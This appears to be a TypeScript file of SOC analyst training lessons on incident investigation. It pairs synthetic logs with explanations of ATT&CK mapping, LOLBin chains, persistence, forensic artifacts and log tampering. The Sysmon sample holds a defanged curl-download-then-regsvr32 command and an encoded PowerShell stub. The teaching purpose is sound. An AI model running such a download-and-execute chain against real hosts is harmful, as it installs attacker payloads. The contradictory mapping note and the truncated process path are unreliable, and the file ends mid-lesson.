// ============================================================
// CyberRange SOC — Academy 5.0 lesson enrichment · SOC-201 (L2)
// Incident Investigator depth: planning, ATT&CK, artifacts,
// anti-forensics, memory, persistence, identity, network,
// queries, C2, infrastructure, cloud, BEC, ransomware,
// insider, exfiltration, Diamond/Pyramid.
// All log samples are SYNTHETIC TRAINING DATA written for this
// lesson. Public addresses use RFC 5737 documentation ranges;
// internal addresses use RFC 1918 space.
// ============================================================

import type { TrackEnrichment } from './academy-enrich'

export const L2_ENRICH: TrackEnrichment = {

  'l2-12': {
    intro: 'L1 triage classifies alerts; L2 investigates incidents — and the difference is method. An incident without a plan becomes log-surfing: hours pass, the scope stays unknown, and the report writes itself from memory. The on-shift problem: open a case with an explicit investigation plan — hypotheses, evidence inventory, timeline skeleton — and run it so that every query either supports or kills a hypothesis. This lesson is the discipline everything else in L2 plugs into.',
    prereqs: ['l1-09', 'l1-13'],
    baseline: [
      { context: 'Case start discipline', normal: 'Case opens with: scope question, initial hypotheses, evidence inventory, owner and cadence', suspicious: 'Case opens with a hunt with no stated question; six hours of queries, no documented finding; conclusion assembled afterward', note: 'The plan is written BEFORE the queries — if you cannot state your hypotheses, you are not investigating, you are browsing' },
      { context: 'Hypothesis handling', normal: 'Each hypothesis gets evidence that would confirm or refute it; refuted ones are recorded as refuted', suspicious: 'Confirmation bias: queries designed to confirm the leading theory; alternative explanations never tested', note: 'Actively try to DISPROVE your favorite hypothesis — the habit that separates defensible conclusions from comfortable ones' },
      { context: 'Timeline construction', normal: 'Every entry has a source, UTC timestamp and confidence; gaps are marked as gaps', suspicious: 'Timelines from memory; mixed time zones; entries without sources; gaps silently smoothed over', note: 'The timeline is the case\'s spine — an entry without a source citation does not belong on it' },
    ],
    evidence: [
      {
        label: 'An investigation plan, opened before the first query', source: 'Case management system (synthetic training data)',
        kind: 'other',
        content: `INC-2262 — Investigation plan (opened 10:05, 4 min after escalation)

SCOPE QUESTION: did the phishing campaign that hit 4 mailboxes
lead to account takeover or code execution, and what is the
blast radius across identity/host/network?

HYPOTHESES (to confirm or KILL):
 H1 credential theft only (mail lure -> credential page)
 H2 credential theft + mailbox persistence (rules/forwarding)
 H3 code execution via attachment (macro/script path)
 H4 none of these — benign/mistake (always keep it)

EVIDENCE INVENTORY (what we have, what we need):
 - mail gateway: delivery + interaction logs [HAVE]
 - proxy: post-click web activity per user [HAVE]
 - IdP: sign-in, MFA, conditional access results [HAVE]
 - EDR/Sysmon: process/file/net per host [HAVE]
 - mailbox audit: rule creation, forwarding [NEED - request]
 - mobile device management (if H1/H2 confirmed) [LATER]

CADENCE: notes every 30 min to case channel; stakeholder update
at 12:00 even if incomplete. OWNER: L2 on duty.

FIRST THREE QUERIES (each tied to a hypothesis):
 Q1 H1/H2: IdP sign-ins for the 4 users, 09:00-now, new ASN?
 Q2 H3: Sysmon process creations on the 4 hosts, 09:00-now?
 Q3 H2: any new mail rules/forwarding for the 4 users?`,
        fields: [
          { name: 'SCOPE QUESTION', meaning: 'one sentence that bounds the case — every later query must serve it' },
          { name: 'H1-H4 with "always keep it"', meaning: 'competing hypotheses including the benign one; refutation is progress' },
          { name: 'EVIDENCE INVENTORY HAVE/NEED', meaning: 'requests (like mailbox audit) get filed EARLY because they arrive slowly' },
          { name: 'FIRST THREE QUERIES', meaning: 'queries tied to hypotheses — not exploratory browsing' },
        ],
        proves: 'The method: a case that can be audited, parallelized and handed over without information loss',
        doesNotProve: 'Anything about the incident itself — the plan is scaffolding, not findings',
        correlateWith: ['the escalation package from L1', 'evidence request tickets Q1-Q3 will spawn'],
      },
      {
        label: 'Timeline skeleton with honest gaps', source: 'Case documentation (synthetic training data)',
        kind: 'other',
        content: `INC-2262 — TIMELINE v2 (all UTC; [S]=source, [C]=confidence)

09:02:11  phishing mail delivered to 4 recipients [S: gateway
          MSG-88214] [C: high]
09:11:42  j.abiodun visited credential page (proxy: hxxps://
          mail-lookalike-example.com/verify) [C: high]
09:12:03  IdP: sign-in FAILURE j.abiodun (new IP 203.0.113.201,
          network unseen for this user) [C: high]
09:12:29  IdP: sign-in SUCCESS j.abiodun (same IP) [C: high]
--- GAP 09:12:29-09:31: no mailbox audit available yet
          (requested 10:07; provider latency ~2h) ---
09:31:15  MFA method change? UNCONFIRMED - requires mailbox +
          MFA admin logs [C: n/a — do not assert]
09:44:02  mail rule created: "Invoice" -> forward to external
          address (from LATER evidence, mailbox audit arrived
          12:03; event time is provider-side) [C: medium —
          provider timestamp, clock drift possible]
10:05:00   case escalated (L1) [C: high]

GAPS: 09:12-09:44 mailbox actions unknown (audit pending);
mobile-channel activity unknown (MDM not yet pulled).`,
        fields: [
          { name: '[S]/[C] tags', meaning: 'every entry carries its source and confidence — the difference between a timeline and a story' },
          { name: '--- GAP --- marker', meaning: 'honest holes in the record, with the reason and the pending request' },
          { name: 'UNCONFIRMED — do not assert', meaning: 'a tempting narrative step explicitly held back until evidence arrives' },
        ],
        proves: 'A defensible spine: what is known, how well, and exactly where the unknowns are',
        doesNotProve: 'Continuity — the gaps are acknowledged precisely because the timeline cannot cover them yet',
        correlateWith: ['the pending mailbox audit request', 'provider clock-drift verification once data arrives'],
      },
    ],
    interview: [
      'How do you open an investigation? Give me the artifacts you create in the first fifteen minutes.',
      'What does a confirmation-biased investigation look like in practice, and how do you design against it?',
      'Why does every timeline entry need a source and confidence tag? Give a failure case.',
    ],
    refs: [
      { label: 'NIST SP 800-86 — Guide to Integrating Forensic Techniques into Incident Response', note: 'the methodology reference for evidence handling and analysis discipline' },
      { label: 'Richards Heuer — Psychology of Intelligence Analysis (CIA CSI)', note: 'the origin of competing-hypotheses thinking that modern investigation methodology borrows' },
    ],
    summary: {
      keyPoints: [
        'Investigate against a written plan: scope question, hypotheses (including benign), evidence inventory, cadence.',
        'Queries serve hypotheses; every hypothesis gets a fair attempt at refutation.',
        'Timelines carry source and confidence per entry; gaps are marked, never smoothed.',
        'Slow-arriving evidence (mailbox audits, provider logs) gets requested in the first minutes.',
      ],
      next: 'The next lesson gives your plan its shared language: MITRE ATT&CK in depth — tactics, techniques and the mapping discipline that makes findings comparable across cases.',
    },
  },

  'l2-04': {
    intro: 'ATT&CK is how the industry communicates adversary behavior — and how you make your investigation legible to every other analyst, detection engineer and intelligence consumer. The on-shift problem: map observed evidence to techniques accurately (not decoratively), because a sloppy mapping corrupts detection coverage analytics, threat hunting priorities and the campaign comparisons that follow. This lesson goes deep on the matrix, the naming discipline and the honest limits of mapping.',
    prereqs: ['l1-15'],
    baseline: [
      { context: 'Technique mapping in tickets', normal: 'Each mapping cites the observed evidence that justifies the technique (event IDs, commands, artifacts)', suspicious: 'Technique names sprinkled as decoration with no evidence linkage; tactic-only mappings that sound informed', note: 'A mapping IS an evidence claim: "I observed behavior consistent with Tnnnn" requires the artifact trail behind it' },
      { context: 'Sub-technique precision', normal: 'The most specific applicable sub-technique, with parent noted (T1059.001 PowerShell)', suspicious: 'Everything mapped to parent techniques; or sub-techniques chosen by name-similarity without checking the definition', note: 'Read the technique page before mapping: the definition includes required evidence and exclusions that name-similarity misses' },
      { context: 'ATT&CK across cases', normal: 'Mappings roll up to coverage/gap analytics that drive detection backlog priorities', suspicious: 'Mappings recorded and never used; coverage reports that no detection work follows', note: 'The mapping\'s value is realized downstream — if your SOC does not consume them, fix the consumption, not the mapping' },
    ],
    evidence: [
      {
        label: 'Evidence-to-technique mapping, done honestly', source: 'Case documentation (synthetic training data)',
        kind: 'other',
        content: `INC-2262 — ATT&CK mapping v1 (evidence-linked)

OBSERVATION 1: excel.exe -> powershell.exe -enc (Sysmon 1, 09:14)
  T1059.001 Command and Scripting Interpreter: PowerShell
  [Execution] — evidence: process lineage + encoded arg
  NOT mapped to T1027 (obfuscation): the -enc flag alone is
  encoding for execution, not confirmed defense evasion;
  resist the tempting extra tag.

OBSERVATION 2: Temp\\update.exe written + executed (Sysmon 1/11)
  T1105 Ingress Tool Transfer [Command and Control] — evidence:
  file written from network session context
  T1036.005 Masquerading: Match Legitimate Name or Location
  [Stealth] — evidence: unsigned binary named "update" in
  Temp — REJECTED: single weak signal (name+location pattern
  is common for legit updaters in user paths? No: Temp +
  unsigned + no metadata = keep, but mark confidence MODERATE.

OBSERVATION 3: HKCU Run key write (blocked) (Sysmon 12/13, 09:16)
  T1547.001 Registry Run Keys / Startup Folder [Persistence]
  — evidence: registry event + blocked-by-policy record

CONFIDENCE LEGEND: HIGH = behavior + artifact + context all
align; MODERATE = pattern present, alternatives not excluded.

MAPPING REVIEWER: second analyst initial here (peer check on
the MODERATE calls).`,
        fields: [
          { name: 'NOT mapped / REJECTED callouts', meaning: 'disciplined restraint: the mapping log shows what you declined to claim and why' },
          { name: 'evidence: lines', meaning: 'every technique tag cites its artifact — the audit trail' },
          { name: 'CONFIDENCE LEGEND', meaning: 'mapping strength stated in advance, applied consistently' },
          { name: 'MAPPING REVIEWER', meaning: 'peer review on judgment calls — mappings are analysis, and analysis gets reviewed' },
        ],
        proves: 'The professional standard: mappings as evidence claims with confidence and restraint',
        doesNotProve: 'That the technique set is complete — later evidence can add mappings; the log is versioned for that reason',
        correlateWith: ['the case timeline', 'the detection-coverage map this feeds'],
      },
      {
        label: 'From one case to a campaign view', source: 'Detection platform / case analytics (synthetic training data)',
        kind: 'query',
        content: `# Techniques across this quarter's confirmed intrusions:

| technique                        | cases | of which BEC | detection exists? |
| T1566.002 Spearphishing Link     |   6   |      4       |        yes        |
| T1078 Valid Accounts             |   5   |      4       |   partial (new-ASN only) |
| T1114 Email Collection (rules)   |   4   |      4       |        no  <- GAP |
| T1059.001 PowerShell             |   3   |      0       |        yes        |
| T1547.001 Run Key persistence    |   3   |      0       |        yes (blocked) |

READING:
- The estate's dominant intrusion pattern is identity-centric
  (valid accounts + mailbox collection) — and the biggest
  coverage GAP (T1114) sits exactly on that path.
- T1078 partial coverage: only new-ASN signal; token replay and
  same-ASN misuse invisible. Detection backlog item DET-77.
- PowerShell cases are a different (malware-delivery) cluster
  with good coverage — different adversary, different fight.

ACTION: DET-77 (mailbox-rule creation detection) moves to
top of backlog with this analysis attached as justification.`,
        fields: [
          { name: 'cases / of which BEC columns', meaning: 'technique frequency split by campaign type — patterns separate' },
          { name: 'detection exists? / GAP', meaning: 'the point of the exercise: adversary reality vs defensive coverage' },
          { name: 'ACTION line', meaning: 'analysis that terminates in a backlog decision — ATT&CK data exists to drive this' },
        ],
        proves: 'How per-case mappings roll up into coverage strategy — the aggregate that justifies detection work',
        doesNotProve: 'Complete adversary picture — it covers OBSERVED cases only; the unobserved are L3 hunting\'s problem',
        correlateWith: ['detection backlog (DET-77)', 'L3 threat-hunting program (for the unobserved)'],
      },
    ],
    interview: [
      'Why is a technique mapping an evidence claim, and what discipline does that impose?',
      'When do you map to a sub-technique versus the parent? Give a case where you rejected a mapping.',
      'How should technique mappings roll up to something a detection team acts on?',
    ],
    refs: [
      { label: 'MITRE ATT&CK Enterprise matrix and technique pages (current version)', note: 'the source of truth — read the technique definition, not the name' },
      { label: 'MITRE ATT&CK: Design and Philosophy (white paper)', note: 'why the knowledge base is behavior-first and what that implies for mapping' },
    ],
    summary: {
      keyPoints: [
        'Mappings are evidence claims: technique + artifact + confidence, with restraint on the tempting extras.',
        'Sub-technique precision comes from reading definitions, not name-matching.',
        'Peer review applies to judgment-call mappings like any other analysis.',
        'Roll-ups (technique × case × coverage) are the bridge from casework to detection strategy.',
      ],
      next: 'Next: the Windows investigation deep-dive — Sysmon, registry and LOLBins at the depth L2 requires.',
    },
  },

  'l2-01': {
    intro: 'Windows is where most intrusions live, and L2 Windows work means reading the endpoint like a forensic record: Sysmon event chains, registry artifacts, and the LOLBins (living-off-the-land binaries) that attackers use precisely because they are legitimate. The on-shift problem: reconstruct what happened on a host from these artifacts, in order, with each inference traceable to an event — and catch the tradecraft that blends into admin activity.',
    prereqs: ['l1-05', 'l2-12'],
    baseline: [
      { context: 'LOLBin usage (regsvr32, rundll32, mshta, certutil)', normal: 'Software installs, legitimate script hosting, admin tooling — signed Microsoft binaries doing their designed jobs', suspicious: 'LOLBin chain downloading OR executing content from user-writable paths or raw IPs; office/pdf parents spawning them', note: 'The binary is never the finding — the ARGUMENTS and PARENTAGE are: what did it load, from where, invoked by what' },
      { context: 'Registry activity', normal: 'Application configuration writes, MRU lists, user preference churn', suspicious: 'Run/RunOnce key writes, service ImagePath changes to non-standard paths, IFEO debugger hijacks, startup-folder redirections', note: 'Location + timing + writer-process: persistence locations written by recently-suspicious processes within minutes of each other tell a story' },
      { context: 'Sysmon coverage', normal: 'Process, network, file, registry events flowing for managed endpoints', suspicious: 'Sysmon config changes, cleared operational logs, or the classic gap — hosts where Sysmon was never installed', note: 'Anti-forensics and coverage gaps look identical from the analyst chair; the difference matters and must be stated' },
    ],
    evidence: [
      {
        label: 'A LOLBin chain, event by event', source: 'Sysmon operational log (synthetic training data)',
        kind: 'sysmon',
        content: `# The chain that delivers stage two (synthetic timeline):

09:14:31  EID 1  excel.exe -> powershell.exe -enc SQBFAFgA...
                 (office parent + encoded args: macro execution)
09:14:33  EID 11 C:\\Users\\m.chen\\AppData\\Local\\Temp\\s2.png
                 written (file create — PNG extension, PE content
                 per later EID 15 hash + sandbox)
09:14:34  EID 1  cmd.exe /c curl -s hxxp://198.51.100.20/s2.png
                 -o %TEMP%\\s2.png && regsvr32 %TEMP%\\s2.png
09:14:35  EID 1  regsvr32.exe (SIGNED Microsoft binary)
                 loading: Temp\\s2.png (execution via proxy)
09:14:36  EID 12/13 HKCU\\...\\Run\\OneDriveSync =
                 %TEMP%\\s2.png  (persistence write, later BLOCKED)
09:14:38  EID 3  regsvr32.exe -> 203.0.113.99:443 (C2 begins)

READING: every step is a legitimate tool; the STORY is the
finding: office macro -> encoded script -> Temp payload ->
signed-binary proxy execution -> Run persistence -> C2.`,
        fields: [
          { name: 'EID 1 chain (parents)', meaning: 'process lineage: the sequence itself is the malicious narrative — no single event is' },
          { name: 'EID 11 s2.png', meaning: 'file create with mismatched content-type costume: extension is disguise, content is payload' },
          { name: 'regsvr32 loading Temp\\s2.png', meaning: 'the LOLBin moment: signed Microsoft binary executing attacker content — bypasses naive allowlisting' },
          { name: 'EID 12/13 + BLOCKED', meaning: 'persistence attempted and blocked — the EDR/policy verdict is part of the record' },
        ],
        proves: 'Complete reconstruction of a proxy-execution attack from standard Sysmon events — no sandbox needed for the story',
        doesNotProve: 'File contents (s2.png is PE) without hash lookup or sandbox — the .png label is inference, verify before asserting',
        correlateWith: ['hash lookup of s2.png', 'network logs for the two destinations', 'the EDR policy block record'],
      },
      {
        label: 'Registry persistence locations — the working set', source: 'Sysmon 12/13/14 + forensic knowledge (synthetic training data)',
        kind: 'registry',
        content: `PERSISTENCE LOCATION                      WHAT WRITES IT NORMALLY
HKCU\\...\\Run, HKLM\\...\\Run                installers, updaters, drivers
HKCU\\...\\RunOnce                          setup routines (runs once)
HKLM\\SYSTEM\\CurrentControlSet\\Services    service installation (SCM)
  \\...\\ImagePath pointing to user-writable
  path                                   <- NEVER normal
HKLM\\...\\Image File Execution Options     debugging config (rare)
  \\Debugger = something else             <- hijack signature
Startup folders (user + all-users)        user shortcuts
Scheduled tasks (file + 4698/4702)        maintenance, admins
WMI event subscriptions                   almost never legitimately
                                          <- near-page-worthy alone

CASE RULE: any write to these locations gets three checks —
(1) WHICH process wrote it (Sysmon 12/13 gives the writer),
(2) WHAT did that process do before (lineage),
(3) WHAT does the written value point at (path + signer).
Two of three pointing at attacker-tradecraft = confirmed
persistence, full stop.`,
        fields: [
          { name: 'ImagePath -> user-writable', meaning: 'services must live in system paths; user-path service binaries are structurally wrong' },
          { name: 'IFEO Debugger', meaning: 'a debugging hook that redirects execution — abused to hijack legitimate binaries; almost never legitimately set' },
          { name: 'WMI event subscriptions', meaning: 'the persistence power-users choice: event-triggered execution, rare in legitimate use' },
          { name: 'the three-check rule', meaning: 'writer + lineage + target: the test that separates persistence from installer noise' },
        ],
        proves: 'A repeatable triage procedure for every persistence-class alert',
        doesNotProve: 'That rare-equals-malicious — WMI subscriptions have legitimate enterprise uses; the three checks decide',
        correlateWith: ['Sysmon 12/13 writer-process events', '4698/4702 task events', 'autoruns-style full-host sweep for siblings'],
      },
    ],
    interview: [
      'Walk me through a LOLBin execution chain and where a naive allowlist misses it.',
      'Name five registry persistence locations and the normal writer of each.',
      'How do you distinguish anti-forensics from a coverage gap when events are missing?',
    ],
    refs: [
      { label: 'Sysinternals documentation — Sysmon event IDs and configuration (Microsoft Learn)', note: 'the event schema you are reading' },
      { label: 'LOLBAS project (lolbas-project.github.io) — living-off-the-land binaries and scripts', note: 'the curated reference for signed-binary abuse techniques' },
    ],
    summary: {
      keyPoints: [
        'LOLBins are never the finding: arguments + parentage + load-target make the case.',
        'Persistence locations have normal writers; the three-check rule (writer, lineage, target) separates installers from intrusions.',
        'Sysmon chains reconstruct complete attack narratives — process, file, registry and network events join on GUIDs.',
        'Missing events mean either anti-forensics or coverage gaps — state which claim your evidence supports.',
      ],
      next: 'Next: the artifact deep-dive — prefetch, amcache, SRUM and the registry as historical evidence beyond live events.',
    },
  },

  'l2-15': {
    intro: 'Live telemetry tells you what is happening; Windows artifacts tell you what HAPPENED — including before your detection window, on hosts without full logging, and after attackers cleaned the obvious traces. Prefetch, amcache, SRUM and the registry hive record execution history, program inventory and network usage in ways attackers routinely forget to wipe. The on-shift problem: know what each artifact proves, its limits, and how to read them as a corroborating historical record.',
    prereqs: ['l2-01'],
    baseline: [
      { context: 'Prefetch state', normal: 'Present on workstations (Win10/11: last 1024 executed binaries per volume), last-run + run-count timestamps', suspicious: 'Prefetch for attacker tools in user paths; run-counts inconsistent with claimed first execution; prefetch SERVICE disabled mid-incident', note: 'Server SKUs often have prefetch disabled by default — absence on a server proves nothing; absence on a workstation mid-case is a finding' },
      { context: 'Amcache / ShimCache contents', normal: 'Long program-execution inventory with paths and (amcache) hashes, surviving reboots', suspicious: 'Amcache entries for dropped tools — especially with execution times BEFORE the assumed intrusion window', note: 'Amcache records FIRST-seen execution inventory: it routinely proves the intrusion started earlier than alert-derived timelines claim' },
      { context: 'SRUM network usage', normal: 'Per-application network byte counts in 30/60-minute buckets — backup agents, browsers, sync clients dominating', suspicious: 'An unknown or renamed application accumulating sustained upload volume — exfiltration quantification when flow data is gone', note: 'SRUM is the after-the-fact exfil measuring stick: it survives even when flow logs rolled over' },
    ],
    evidence: [
      {
        label: 'Prefetch record — execution history in a file', source: 'C:\\Windows\\Prefetch (synthetic training data)',
        kind: 'forensic',
        content: `FILE: PSEXESVC.EXE-89F2A1C4.pf  (synthetic parsed view)
  Executable: C:\\Windows\\PSEXESVC.exe
  Run count:  3
  Last run:   2026-03-12T22:41:07Z   (UTC)
  Earlier runs (Win10+ stores up to 8):
    2026-03-12T22:14:03Z, 2026-03-12T22:03:51Z
  Files/devices referenced: TCP sockets, ADMIN$ share paths,
    srvsvc-related modules
  Volume: C: (serial 4A21-...)

READING:
- PsExec service-side artifact: the REMOTE side of a PsExec
  execution ran here — someone executed this service as part
  of remote service installation (lateral movement).
- Run times 22:03, 22:14, 22:41 on Mar 12 — TWO DAYS before
  the alert that opened this case (Mar 14).
- Case impact: intrusion timeline moves back 48h; scope query
  window widens accordingly.`,
        fields: [
          { name: 'Run count / last run / earlier runs', meaning: 'execution history: how many times, when — Windows 10+ keeps the last 8 timestamps' },
          { name: 'PSEXESVC.exe', meaning: 'the service half of PsExec: its presence means REMOTE service installation happened ON this host' },
          { name: 'files referenced', meaning: 'corroborating context: ADMIN$ paths and socket modules match remote-service behavior' },
          { name: 'Case impact note', meaning: 'the artifact rewriting the timeline — the reason historical artifacts matter' },
        ],
        proves: 'That specific executables ran, how often, and when — including before the detection window',
        doesNotProve: 'Who ran them or from where — prefetch has no user or source; pair it with logon events (4624 type 3) and the amcache for the origin',
        correlateWith: ['Security log 7045 (service install) for the same window', '4624 type-3 logons matching the prefetch times', 'amcache entries for the same binaries'],
      },
      {
        label: 'Amcache + SRUM together: the earlier-start and the exfil number', source: 'Amcache.hve + SRUDB.dat parsed views (synthetic training data)',
        kind: 'forensic',
        content: `AMCACHE excerpt (application file inventory, synthetic):
  Path: C:\\Users\\Public\\locker.exe
  SHA1: 3F9A... (first 32 hex of SHA1 stored)
  First-execution-linked timestamp: 2026-03-12T21:58:33Z
  -> locker.exe existed and was inventoried 21:58 Mar 12 —
     2h03m BEFORE the earliest prefetch run (22:03).
  -> staging preceded execution; widen the search window.

SRUM excerpt (network usage per app, 30-min buckets):
  App: \\Device\\HarddiskVolume3\\Users\\Public\\locker.exe
  22:00-22:30  sent 184 MB   received 1.2 MB
  22:30-23:00  sent 201 MB   received 0.9 MB
  23:00-23:30  sent   0 MB   received 0 MB   (isolated 23:05)
  TOTAL: 385 MB uploaded by the ransomware binary BEFORE
  containment — quantified exfiltration from an artifact the
  attacker did not clean.`,
        fields: [
          { name: 'amcache first-seen timestamps', meaning: 'program inventory with hashes — proves existence and identity, pushes timelines back' },
          { name: 'SRUM per-app byte buckets', meaning: 'the exfiltration measurement: which application moved how much, when' },
          { name: 'sent >> received asymmetry', meaning: '184:1 upload ratio — data LEAVING, not sync/backup\'s balanced patterns' },
        ],
        proves: 'Historical execution (amcache) and quantified network impact (SRUM) that survive log deletion and rollover',
        doesNotProve: 'Destination or content — SRUM counts bytes, not addresses; destinations need flow/pcap-era evidence or memory',
        correlateWith: ['flow logs if still retained', 'the binary\'s hash across the estate (other victims?)', 'memory image for C2 config'],
      },
    ],
    interview: [
      'Prefetch is missing on a server you are investigating. What does that prove, and what would it mean on a workstation?',
      'How does amcache change an intrusion timeline, and what does it NOT tell you?',
      'Flow logs have rolled over on an exfil case. How do you quantify what left?',
    ],
    refs: [
      { label: 'Microsoft documentation — Prefetch files and Superfetch/SysMain behavior; SANS Windows Forensic Analysis posters', note: 'artifact internals from the source plus the classic field reference' },
      { label: "SRUM research — 'Forensic Implications of Windows 10 SRUM' (SANS DFIR literature)", note: 'the original public documentation of SRUM forensics' },
    ],
    summary: {
      keyPoints: [
        'Historical artifacts extend visibility: prefetch (execution timing), amcache (inventory + hashes), SRUM (per-app network volume).',
        'They answer questions live logs cannot: earlier start times, pre-coverage activity, quantified exfil after rollover.',
        'Each has blind spots — no user attribution in prefetch, no destinations in SRUM — pair artifacts to cover each other.',
        'Artifact absence has different meanings on different SKUs and configurations — state your reasoning.',
      ],
      next: 'Next: anti-forensics and log tampering — recognizing the erased trail and what the erasure itself leaves behind.',
    },
  },

  'l2-16': {
    intro: 'Attackers erase trails: logs cleared, timestamps falsified, tools deleted. But erasure leaves its own evidence — the clearing event fires an event, timestomping distorts in detectable ways, and deletion leaves artifacts in artifacts (prefetch for the deleting tool, amcache for the deleted one). The on-shift problem: recognize tampering, document absence honestly as math (record-number gaps), and refuse the two classic failures — assuming tampering without evidence, or assuming gaps are innocent.',
    prereqs: ['l2-15'],
    baseline: [
      { context: 'Log clearing events', normal: 'Cleared logs following documented maintenance/retention rotation, with change tickets', suspicious: 'Event 1102 (Security) or 104 (System) outside maintenance windows, on in-scope hosts, mid-incident', note: 'The clearing event is itself near-zero-noise signal on servers: treat as hostile until a change window explains it' },
      { context: 'Record-number continuity', normal: 'EventRecordIDs ascend monotonically per channel, gaps only at documented rollovers', suspicious: 'Interior gaps in record sequences with forwarder healthy and host up — selective deletion signature', note: 'Do the math like a finding: window + first/last record numbers + gap size + exclusions checked + assessed conclusion' },
      { context: 'File timestamps', normal: 'Creation times precede modification times on legitimately-installed software; $STANDARD_INFORMATION shifts with copies', suspicious: 'Executable with modification time years before its creation time, or timestamps matching system files on a Temp-path binary', note: 'NTFS keeps $SI (the easy-to-stomp one) AND $FILE_NAME (harder to reach) — divergence between them is the timestomp tell' },
    ],
    evidence: [
      {
        label: 'Event 1102 and the math of absence', source: 'Windows Security log (synthetic training data)',
        kind: 'winevent',
        content: `EventID: 1102
TimeCreated: 2026-03-14T02:50:47.113Z
Channel: Security
Machine: srv-fin-db-03.corp.example
SubjectUserSid: S-1-5-21-...-1109   (svc_backup context)
Process: C:\\Windows\\System32\

CONTEXT (the math that matters):
- Security log now starts 02:50:52 (post-clear start entry).
- Forwarder: continuous heartbeat through the window — no
  collection gap.
- Host uptime: continuous since Mar 01 — no reboot.
- Prior log (retained copy): last record 118234 at 02:10:12;
  new log first record 118741 at 02:50:52.
- 506 record numbers (118235-118740) unaccounted for.

FINDING (written as analysis):
Security log on srv-fin-db-03: no records 02:10:12-02:50:52;
506 events (record numbers 118235-118740) unaccounted;
forwarder healthy; host up; rollover not configured to clear;
no change ticket in window. ASSESSED: log cleared by an
authenticated context holding privilege — the act itself is
incident-grade (defense impairment: indicator-removal class behavior)
and dates attacker admin access to before 02:10.`,
        fields: [
          { name: 'EventID 1102', meaning: 'the Security channel\'s own record that it was cleared — tampering that testifies against itself' },
          { name: 'record-number math', meaning: '118235-118740 missing with healthy forwarder: absence quantified, not waved at' },
          { name: 'exclusions listed', meaning: 'forwarder, uptime, rollover, change ticket — each alternative ruled out WITH its evidence' },
          { name: 'ASSESSED conclusion', meaning: 'the defensible statement: what happened, its classification, and what it implies (privileged access BEFORE the gap)' },
        ],
        proves: 'Absence documented as a finding: a specific gap, quantified, with alternatives excluded and an assessment',
        doesNotProve: 'What the deleted events contained — that is unknowable; state it and reconstruct from OTHER telemetry (network, other hosts, artifacts)',
        correlateWith: ['event 7045/4624 for the clearing context around 02:50', 'network flows for the host in the gap window', 'prefetch/amcache for the tooling used'],
      },
      {
        label: 'Timestomping — the two timestamps disagree', source: 'Forensic examination (synthetic training data)',
        kind: 'forensic',
        content: `FILE: C:\\Users\\Public\\locker.exe (synthetic parsed view)

$STANDARD_INFORMATION (what Explorer shows; trivially settable):
  Created:    2023-08-14T10:00:00Z
  Modified:   2023-08-14T10:00:00Z

$FILE_NAME (NTFS-internal; far harder to alter):
  Created:    2026-03-12T21:58:33Z
  Modified:   2026-03-12T22:41:02Z

MFT record: 118,442   Parent: \\Users\\Public\\
Prefetch: last run 2026-03-12T22:41:07Z (matches $FILE_NAME)

READING:
- $SI says Aug 2023 (predating the intrusion by years — the
  costume); $FILE_NAME says Mar 12 2026 (the truth).
- $FILE_NAME + Prefetch + amcache triangulate: real execution
  Mar 12, 22:41.
- The STOMPING ITSELF is evidence: it required write access +
  intent, and it dates the attacker's presence to when the
  stomping happened (near Mar 12).

CROSS-CHECK for the ticket: any file whose $SI predates its
parent-directory $FILE_NAME creation is anatomically impossible
— the quick screen for further stomped files.`,
        fields: [
          { name: '$STANDARD_INFORMATION', meaning: 'the user-facing timestamps — settable with simple API calls; the attacker\'s version' },
          { name: '$FILE_NAME', meaning: 'NTFS-maintained timestamps — far harder to falsify without raw-volume access; the forensic anchor' },
          { name: 'triangulation note', meaning: 'three independent sources agreeing on the real time — how timestamp disputes get settled' },
          { name: 'impossibility cross-check', meaning: 'file older than its own parent directory: a screening rule for finding more stomped files' },
        ],
        proves: 'Timestomping detected and dated: the falsification itself becomes evidence of attacker intent and presence',
        doesNotProve: 'Who performed it — timestamps carry no identity; the writing PROCESS (if captured) does',
        correlateWith: ['Sysmon 2 (file-creation-time change events, when configured)', 'the MFT for sibling stomped files', 'the binary\'s real execution evidence (prefetch/amcache)'],
      },
    ],
    interview: [
      'What does event 1102 mean, and what math turns a cleared log into a quantified finding?',
      'Explain $SI vs $FILE_NAME timestamps and how their disagreement exposes timestomping.',
      'A gap appears in an in-scope host\'s Security log. Walk me through ruling out innocent explanations.',
    ],
    refs: [
      { label: 'Microsoft documentation — event 1102 (audit log cleared) and wevtutil behavior', note: 'the tampering events from the vendor\'s own documentation' },
      { label: 'Brian Carrier — File System Forensic Analysis (NTFS timestamp internals)', note: 'the reference for $SI/$FILE_NAME mechanics' },
    ],
    summary: {
      keyPoints: [
        'Erasure leaves evidence: 1102/104 events fire on clearing; record-number math quantifies the gap; alternatives get excluded explicitly.',
        'Timestomping: $SI is the costume, $FILE_NAME is the anchor; triangulate with prefetch/amcache.',
        'The act of tampering is itself incident-grade (log clearing = defense impairment) and dates attacker privilege.',
        'Document absence as findings with math — never as a shrug, never as an assumption.',
      ],
      next: 'Next: memory forensics — the volatile evidence layer where running code, credentials and C2 configurations survive until the plug is pulled.',
    },
  },

  'l2-17': {
    intro: 'Memory is the only place where running code, live credentials, decrypted content and C2 configurations exist together — and it dies at power-off. L2 responders do not need to be full-time malware analysts, but they must know when to image memory, how to preserve it, and the core Volatility-style triage that turns a 4 GB dump into case answers: what was running, what was hiding, what was connected, what was in the caches. The on-shift problem: acquire memory at the right moment and extract the pivot points that disk and logs cannot give you.',
    prereqs: ['l2-01', 'l1-13'],
    baseline: [
      { context: 'Acquisition timing', normal: 'Memory captured BEFORE isolation (or immediately after, per capability) on compromised hosts during incident response', suspicious: 'Hosts powered off "to be safe" before imaging; memory captured hours after containment (evidence decayed or gone)', note: 'The order-of-operations lesson from L1, at L2 depth: seconds matter less than minutes, but minutes matter a lot' },
      { context: 'Triage findings in memory', normal: 'Process list matching the endpoint\'s live inventory; browser caches holding expected URLs', suspicious: 'Processes absent from EDR\'s view (hollowing, DKOM-style hiding), plaintext credentials from injection victims, C2 configs in unlinked-but-resident code', note: 'Memory is where attackers are MOST exposed: packed binaries unpack, encrypted config decrypts, hiding techniques themselves become visible' },
      { context: 'Credential material in memory', normal: 'Expected logon-session artifacts on multi-user systems (LSASS naturally caches credentials)', suspicious: 'LSASS holding credentials of accounts never seen logging into THIS host — the lateral-movement smoking gun', note: 'Treat dumps as ultra-sensitive evidence: handle per policy, store encrypted, access logged — they are skeleton keys' },
    ],
    evidence: [
      {
        label: 'Memory triage — the first ten commands and what they answer', source: 'Volatility-style analysis session (synthetic training data)',
        kind: 'forensic',
